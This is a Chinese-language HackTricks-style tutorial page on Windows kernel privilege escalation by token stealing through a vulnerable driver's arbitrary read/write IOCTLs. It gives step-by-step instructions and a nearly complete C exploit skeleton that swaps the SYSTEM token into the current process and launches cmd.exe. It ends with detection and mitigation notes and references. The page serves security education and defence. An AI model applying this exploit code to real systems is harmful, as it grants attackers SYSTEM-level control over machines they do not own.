# <span class="translation-source-anchor" id="windows-kernel-eop-token-stealing-with-arbitrary-kernel-rw"></span>Windows 内核权限提升：通过任意内核读写窃取令牌

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>概述

如果存在漏洞的驱动程序公开了一个 IOCTL，使攻击者能够任意读取和/或写入内核，那么通常可以通过窃取 SYSTEM 访问令牌来提升至 NT AUTHORITY\SYSTEM。此技术会将 SYSTEM 进程 EPROCESS 中的 Token 指针复制到当前进程的 EPROCESS 中。<sup>[[2]](#references)</sup>

其原理如下：
- 每个进程都有一个 EPROCESS 结构，其中包含（以及其他字段）一个 Token（实际上是指向令牌对象的 EX_FAST_REF）。
- SYSTEM 进程（PID 4）持有一个启用了所有特权的令牌。
- 将当前进程 EPROCESS.Token 替换为 SYSTEM 令牌指针，可立即使当前进程以 SYSTEM 身份运行。<sup>[[1]](#references)</sup>

> EPROCESS 中的偏移量因 Windows 版本而异。请动态确定偏移量（符号），或使用特定版本的常量。还要记住，EPROCESS.Token 是一个 EX_FAST_REF（低 3 位是引用计数标志）。

## <span class="translation-source-anchor" id="high-level-steps"></span>高层步骤

1) 定位 ntoskrnl.exe 基址，并解析 PsInitialSystemProcess 的地址。
   - 在用户模式下，使用 NtQuerySystemInformation(SystemModuleInformation) 或 EnumDeviceDrivers 获取已加载驱动程序的基址。
   - 将 PsInitialSystemProcess 的偏移量（通过符号/逆向分析获得）加到内核基址上，得到其地址。
2) 读取 PsInitialSystemProcess 处的指针 → 这是指向 SYSTEM 的 EPROCESS 的内核指针。
3) 从 SYSTEM EPROCESS 中读取 UniqueProcessId 和 ActiveProcessLinks 偏移量，以遍历 EPROCESS 结构的双向链表（ActiveProcessLinks.Flink/Blink），直到找到 UniqueProcessId 等于 GetCurrentProcessId() 的 EPROCESS。保存以下两项：
   - EPROCESS_SYSTEM（SYSTEM 的 EPROCESS）
   - EPROCESS_SELF（当前进程的 EPROCESS）
4) 读取 SYSTEM 令牌值：Token_SYS = *(EPROCESS_SYSTEM + TokenOffset)。
   - 清除低 3 位：Token_SYS_masked = Token_SYS & ~0xF（通常为 ~0xF 或 ~0x7，具体取决于版本；在 x64 上使用低 3 位，即 0xFFFFFFFFFFFFFFF8 掩码）。
5) 选项 A（常见）：保留当前令牌的低 3 位，并将其拼接到 SYSTEM 指针上，以保持嵌入的引用计数一致。
   - Token_ME = *(EPROCESS_SELF + TokenOffset)
   - Token_NEW = (Token_SYS_masked | (Token_ME & 0x7))
6) 使用内核写入原语将 Token_NEW 写回 (EPROCESS_SELF + TokenOffset)。
7) 当前进程现在已是 SYSTEM。可选：启动新的 cmd.exe 或 powershell.exe 进行确认。<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="pseudocode"></span>伪代码

下面是一个框架，仅使用易受攻击驱动程序的两个 IOCTL：一个用于 8 字节内核读取，另一个用于 8 字节内核写入。请替换为你的驱动程序接口。<sup>[[1]](#references)</sup>

```c
#include <Windows.h>
#include <Psapi.h>
#include <stdint.h>

// Device + IOCTLs are driver-specific
#define DEV_PATH   "\\\\.\\VulnDrv"
#define IOCTL_KREAD  CTL_CODE(FILE_DEVICE_UNKNOWN, 0x801, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_KWRITE CTL_CODE(FILE_DEVICE_UNKNOWN, 0x802, METHOD_BUFFERED, FILE_ANY_ACCESS)

// Version-specific (examples only – resolve per build!)
static const uint32_t Off_EPROCESS_UniquePid    = 0x448; // varies
static const uint32_t Off_EPROCESS_Token        = 0x4b8; // varies
static const uint32_t Off_EPROCESS_ActiveLinks  = 0x448 + 0x8; // often UniquePid+8, varies

BOOL kread_qword(HANDLE h, uint64_t kaddr, uint64_t *out) {
    struct { uint64_t addr; } in; struct { uint64_t val; } outb; DWORD ret;
    in.addr = kaddr; return DeviceIoControl(h, IOCTL_KREAD, &in, sizeof(in), &outb, sizeof(outb), &ret, NULL) && (*out = outb.val, TRUE);
}
BOOL kwrite_qword(HANDLE h, uint64_t kaddr, uint64_t val) {
    struct { uint64_t addr, val; } in; DWORD ret;
    in.addr = kaddr; in.val = val; return DeviceIoControl(h, IOCTL_KWRITE, &in, sizeof(in), NULL, 0, &ret, NULL);
}

// Get ntoskrnl base (one option)
uint64_t get_nt_base(void) {
    LPVOID drivers[1024]; DWORD cbNeeded;
    if (EnumDeviceDrivers(drivers, sizeof(drivers), &cbNeeded) && cbNeeded >= sizeof(LPVOID)) {
        return (uint64_t)drivers[0]; // first is typically ntoskrnl
    }
    return 0;
}

int main(void) {
    HANDLE h = CreateFileA(DEV_PATH, GENERIC_READ|GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
    if (h == INVALID_HANDLE_VALUE) return 1;

    // 1) Resolve PsInitialSystemProcess
    uint64_t nt = get_nt_base();
    uint64_t PsInitialSystemProcess = nt + /*offset of symbol*/ 0xDEADBEEF; // resolve per build

    // 2) Read SYSTEM EPROCESS
    uint64_t EPROC_SYS; kread_qword(h, PsInitialSystemProcess, &EPROC_SYS);

    // 3) Walk ActiveProcessLinks to find current EPROCESS
    DWORD myPid = GetCurrentProcessId();
    uint64_t cur = EPROC_SYS; // list is circular
    uint64_t EPROC_ME = 0;
    do {
        uint64_t pid; kread_qword(h, cur + Off_EPROCESS_UniquePid, &pid);
        if ((DWORD)pid == myPid) { EPROC_ME = cur; break; }
        uint64_t flink; kread_qword(h, cur + Off_EPROCESS_ActiveLinks, &flink);
        cur = flink - Off_EPROCESS_ActiveLinks; // CONTAINING_RECORD
    } while (cur != EPROC_SYS);

    // 4) Read tokens
    uint64_t tok_sys, tok_me;
    kread_qword(h, EPROC_SYS + Off_EPROCESS_Token, &tok_sys);
    kread_qword(h, EPROC_ME  + Off_EPROCESS_Token, &tok_me);

    // 5) Mask EX_FAST_REF low bits and splice refcount bits
    uint64_t tok_sys_mask = tok_sys & ~0xF; // or ~0x7 on some builds
    uint64_t tok_new = tok_sys_mask | (tok_me & 0x7);

    // 6) Write back
    kwrite_qword(h, EPROC_ME + Off_EPROCESS_Token, tok_new);

    // 7) We are SYSTEM now
    system("cmd.exe");
    return 0;
}
```

Notes:
- 偏移量：使用 WinDbg 的 `dt nt!_EPROCESS` 配合目标的 PDB，或使用运行时符号加载器，以获取正确的偏移量。不要盲目硬编码。
- 掩码：在 x64 上，令牌是一个 EX_FAST_REF；低 3 位是引用计数位。保留令牌原有的低位，可避免立即出现引用计数不一致。
- 稳定性：优先提升当前进程的权限；如果提升的是一个短暂运行的辅助进程，它退出时你可能会失去 SYSTEM 权限。<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="detection--mitigation"></span>检测与缓解
- 加载未签名或不受信任的第三方驱动程序，且这些驱动程序暴露了强大的 IOCTL，是问题的根源。
- 内核驱动程序阻止列表（HVCI/CI）、DeviceGuard 和攻击面缩减规则可以阻止易受攻击的驱动程序加载。
- EDR 可以监视用于实现任意读写的可疑 IOCTL 序列，以及令牌交换行为。

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [HTB Reaper：格式字符串信息泄露 + 栈缓冲区溢出 → VirtualAlloc ROP（RCE）和内核令牌窃取](https://0xdf.gitlab.io/2025/08/26/htb-reaper.html)
- [2] [FuzzySecurity – Windows 内核漏洞利用开发（令牌窃取示例）](https://www.fuzzysecurity.com/tutorials/expDev/17.html)

{{#include ../../banners/hacktricks-training.md}}
